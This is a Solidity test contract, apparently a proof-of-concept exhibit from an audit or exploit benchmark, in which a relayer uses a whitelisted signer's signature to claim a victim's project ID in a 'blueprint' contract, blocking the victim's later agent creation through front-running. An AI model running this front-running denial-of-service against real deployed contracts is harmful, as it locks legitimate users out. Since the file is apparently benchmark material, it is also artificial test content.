// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_295_L04_r3 is ExhibitHarness {
    uint256 private constant SIGNER_PK = 0xB0B;

    address private signer;
    address private relayer = address(0xBEEF);
    address private victim = address(0xCAFE);

    MockERC721 private nft;

    bytes32 private projectIdBefore = keccak256("victim-before");
    bytes32 private projectIdAttack = keccak256("victim-attack");

    string private base64Proposal = "base64-proposal";
    string private serverURL = "https://server.example";

    uint256 private tokenIdAttack = 1;
    uint256 private tokenIdVictimBefore = 2;
    uint256 private tokenIdVictimAfter = 3;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        signer = vm.addr(SIGNER_PK);

        _victim(victim);
        _attacker(relayer);
        _attacker(signer);
        _protocol(address(blueprint));

        _setup();

        bool okBefore = _probeVictim(projectIdBefore, tokenIdVictimBefore);
        assertTrue(okBefore, "legitimate victim creation failed before attack");

        _attack();

        // Attacker's whitelist-sig path occupied the victim's projectId.
        assertEq(
            blueprint.getLatestUserProjectID(signer),
            projectIdAttack,
            "attacker did not occupy projectId"
        );

        bool okAfter = _probeVictim(projectIdAttack, tokenIdVictimAfter);
        assertFalse(okAfter, "victim was not blocked after attacker occupied projectId");
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);

        nft.mint(signer, tokenIdAttack);
        nft.mint(victim, tokenIdVictimBefore);
        nft.mint(victim, tokenIdVictimAfter);
    }

    function _probeVictim(bytes32 pid, uint256 tokenId) private returns (bool) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            base64Proposal,
            dummyAddress,
            serverURL,
            tokenId
        );

        vm.prank(victim);
        return _probe("victimCreateAgentWithNFT", address(blueprint), data);
    }

    function _attack() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectIdAttack, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.createAgentWithWhitelistUsersWithSig(
            projectIdAttack,
            base64Proposal,
            dummyAddress,
            serverURL,
            tokenIdAttack,
            signature
        );
    }
}
